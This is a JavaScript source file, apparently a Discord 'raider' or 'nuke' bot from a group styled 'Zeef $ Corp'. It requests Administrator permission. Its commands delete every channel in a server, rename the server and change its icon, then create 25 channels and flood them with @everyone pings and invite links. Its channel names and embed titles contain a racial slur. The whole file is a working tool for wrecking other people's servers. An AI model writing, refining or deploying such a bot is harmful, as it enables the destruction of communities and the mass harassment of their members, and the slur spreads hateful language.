const fs = require('fs');
const path = require('path');
const {
    Client,
    GatewayIntentBits,
    PermissionFlagsBits,
    EmbedBuilder,
    ChannelType,
    AttachmentBuilder
} = require('discord.js');

const CONFIG = {
    token: 'bot_tocken',
    prefix: '$',
    blockedGuildId: '1570596361278062722',  // Esto sirve por si quieres que no puedan usar los comandos dentro de tu server e.e
    serverName: ' ̷R̷a̷i̷d̷e̷r̷ ̷b̷y̷ ̷Z̷e̷e̷f̷ ̷$̷ ̷C̷o̷r̷p̷',
    arrowEmoji: '<a:arrow:1573357621782519908>',
    pingText: '@everyone @here',
    paths: {
        banner1: path.join(__dirname, 'img', 'banner-1.gif'),
        banner2: path.join(__dirname, 'img', 'banner-2.gif'),
        serverIcon: path.join(__dirname, 'img', 'server-icono.png')
    },
    categoriesCount: 5,
    channelsPerCategory: 5,
    messagesPerChannel: 5,
    channelName: ' ̷z̷e̷e̷f̷ ̷c̷o̷r̷p̷ ̷n̷i̷g̷g̷a̷s̷ ☣'
};

const client = new Client({
    intents: [
        GatewayIntentBits.Guilds,
        GatewayIntentBits.GuildMessages,
        GatewayIntentBits.MessageContent
    ]
});

function printBanner() {
    const inviteLink = client.generateInvite({
        scopes: ['bot'],
        permissions: [PermissionFlagsBits.Administrator]
    });

    console.clear();
    console.log(`\x1b[91m
            _____      __      _     __   _____                       __
           / ___/_____/ /_  __(_)___/ /  / ___/____ ___  ______ _____/ /
           \\__ \\/ ___/ / / / / / __  /   \\__ \\/ __ \`/ / / / __ \`/ __  / 
          ___/ / /__/ / /_/ / / /_/ /   ___/ / /_/ / /_/ / /_/ / /_/ /  
         /____/\\___/_/\\__,_/_/\\__,_/   /____/\\__, /\\__,_/\\__,_/\\__,_/   
                                               /_/                      

    discord.gg/Zeef $ Corp
    Bot: ${inviteLink}
\x1b[0m`);
}

async function deleteAllChannels(guild) {
    const channels = await guild.channels.fetch();
    const deletions = [];

    for (const [, channel] of channels) {
        if (!channel) continue;
        deletions.push(channel.delete().catch((err) => {
            console.error(`Error borrando canal ${channel.name}:`, err.message);
            return null;
        }));
    }

    await Promise.allSettled(deletions);
}

async function handlePing(message) {
    const apiPing = Math.round(client.ws.ping);
    await message.reply(`Latencia: **${apiPing}ms**`);
}

async function handleHelp(message) {
    const p = CONFIG.prefix;
    const e = CONFIG.arrowEmoji;
    const files = [];

    const embed = new EmbedBuilder()
        .setTitle('Comandos Disponibles ⚠')
        .setColor(0xFF0000)
        .setDescription('Lista de comandos del bot:')
        .addFields(
            { name: `${e} ${p}ping`, value: 'Muestra la latencia del bot.' },
            { name: `${e} ${p}help`, value: 'Envía este mensaje directo con la lista de comandos.' },
            { name: `${e} ${p}nuked`, value: 'Borra todos los canales, crea zeef-corp y envía un mensaje con @everyone @here.' },
            { name: `${e} ${p}zfx`, value: 'Cambia nombre e ícono del server, borra canales, crea 5 categorías con 5 canales zeef-corp cada una y envía 5 embeds con banner y @everyone @here por canal.' }
        )
        .setFooter({ text: 'Zeef $ Corp' });

    if (fs.existsSync(CONFIG.paths.banner2)) {
        files.push(new AttachmentBuilder(CONFIG.paths.banner2, { name: 'banner-2.gif' }));
        embed.setImage('attachment://banner-2.gif');
    }

    try {
        await message.author.send({ embeds: [embed], files });
        await message.reply('Te envié los comandos por mensaje privado.');
    } catch {
        await message.reply('No pude enviarte un MD. Asegúrate de tener los mensajes directos abiertos.');
    }
}

async function handlenuked(message) {
    if (!message.guild.members.me.permissions.has(PermissionFlagsBits.ManageChannels)) {
        await message.reply('Me falta el permiso de **Administrar Canales** para borrar y crear canales.');
        return;
    }

    try {
        await deleteAllChannels(message.guild);

        const channel = await message.guild.channels.create({
            name: CONFIG.channelName,
            type: ChannelType.GuildText
        });

        await channel.send({
            content: `${CONFIG.pingText} Te nukee el discord xdd e.e https://discord.gg/UYhrwwpgXk`,
            allowedMentions: { parse: ['everyone'] }
        }).catch((err) => console.error('Error enviando mensaje en nuked:', err.message));
    } catch (error) {
        console.error('Error en handlenuked:', error);
    }
}

async function handleZxf(message) {
    const me = message.guild.members.me;
    if (!me.permissions.has(PermissionFlagsBits.ManageGuild) || !me.permissions.has(PermissionFlagsBits.ManageChannels)) {
        await message.reply('Me faltan permisos (**Administrar Servidor** o **Administrar Canales**).');
        return;
    }

    console.log('[ZFX] Iniciando en:', message.guild.name);

    try {
        const guild = message.guild;

        if (CONFIG.serverName) {
            await guild.setName(CONFIG.serverName).catch((err) => {
                console.error('[ZFX] Error cambiando nombre:', err.message);
            });
        }

        if (fs.existsSync(CONFIG.paths.serverIcon)) {
            await guild.setIcon(CONFIG.paths.serverIcon).catch((err) => {
                console.error('[ZFX] Error cambiando ícono:', err.message);
            });
        }

        await deleteAllChannels(guild);

        const cleanTextChannelName = CONFIG.channelName
            .normalize('NFD')
            .replace(/[\u0300-\u036f]/g, '')
            .replace(/[^a-zA-Z0-9-_ ]/g, '')
            .trim()
            .toLowerCase()
            .replace(/\s+/g, '-') || 'zeef-corp';

        const textChannels = [];
        for (let c = 0; c < CONFIG.categoriesCount; c++) {
            const category = await guild.channels.create({
                name: CONFIG.channelName,
                type: ChannelType.GuildCategory
            }).catch((err) => {
                console.error('[ZFX] Error creando categoría:', err.message);
                return null;
            });

            if (!category) continue;

            for (let ch = 0; ch < CONFIG.channelsPerCategory; ch++) {
                const textChannel = await guild.channels.create({
                    name: cleanTextChannelName,
                    type: ChannelType.GuildText,
                    parent: category.id
                }).catch((err) => {
                    console.error('[ZFX] Error creando canal de texto:', err.message);
                    return null;
                });

                if (textChannel) {
                    textChannels.push(textChannel);
                }
            }
        }

        console.log(`[ZFX] Canales creados: ${textChannels.length}`);

        const hasBanner1 = fs.existsSync(CONFIG.paths.banner1);
        const sendTasks = [];

        for (const textChannel of textChannels) {
            for (let m = 0; m < CONFIG.messagesPerChannel; m++) {
                const embed = new EmbedBuilder()
                    .setTitle(' ̷z̷e̷e̷f̷ ̷c̷o̷r̷p̷ ̷n̷i̷g̷g̷a̷s̷')
                    .setDescription('https://discord.gg/UYhrwwpgXk')
                    .setColor(0xFF0000);

                const files = [];
                if (hasBanner1) {
                    files.push(new AttachmentBuilder(CONFIG.paths.banner1, { name: 'banner-1.gif' }));
                    embed.setImage('attachment://banner-1.gif');
                }

                sendTasks.push(
                    textChannel.send({
                        content: CONFIG.pingText,
                        embeds: [embed],
                        files,
                        allowedMentions: { parse: ['everyone'] }
                    }).catch((err) => {
                        console.error(`[ZFX] Error enviando en #${textChannel.name}:`, err.message);
                        return null;
                    })
                );
            }
        }

        const batchSize = 5;
        for (let i = 0; i < sendTasks.length; i += batchSize) {
            await Promise.allSettled(sendTasks.slice(i, i + batchSize));
        }

        console.log('[ZFX] Finalizado.');
    } catch (error) {
        console.error('[ZFX] Error general:', error);
    }
}

const commands = {
    ping: handlePing,
    help: handleHelp,
    nuked: handlenuked,
    zxf: handleZxf,
};

client.once('ready', printBanner);

client.on('error', (err) => {
    console.error('Error de cliente:', err);
});

client.on('messageCreate', async (message) => {
    if (message.author.bot || !message.guild) return;
    if (CONFIG.blockedGuildId && message.guild.id === CONFIG.blockedGuildId) return;
    if (!message.content.startsWith(CONFIG.prefix)) return;

    const args = message.content.slice(CONFIG.prefix.length).trim().split(/\s+/);
    const commandName = args.shift()?.toLowerCase();
    const handler = commandName ? commands[commandName] : null;

    if (handler) {
        await handler(message, args);
    }
});

client.login(CONFIG.token).catch((err) => {
    console.error('Error al iniciar sesión con el token:', err);
});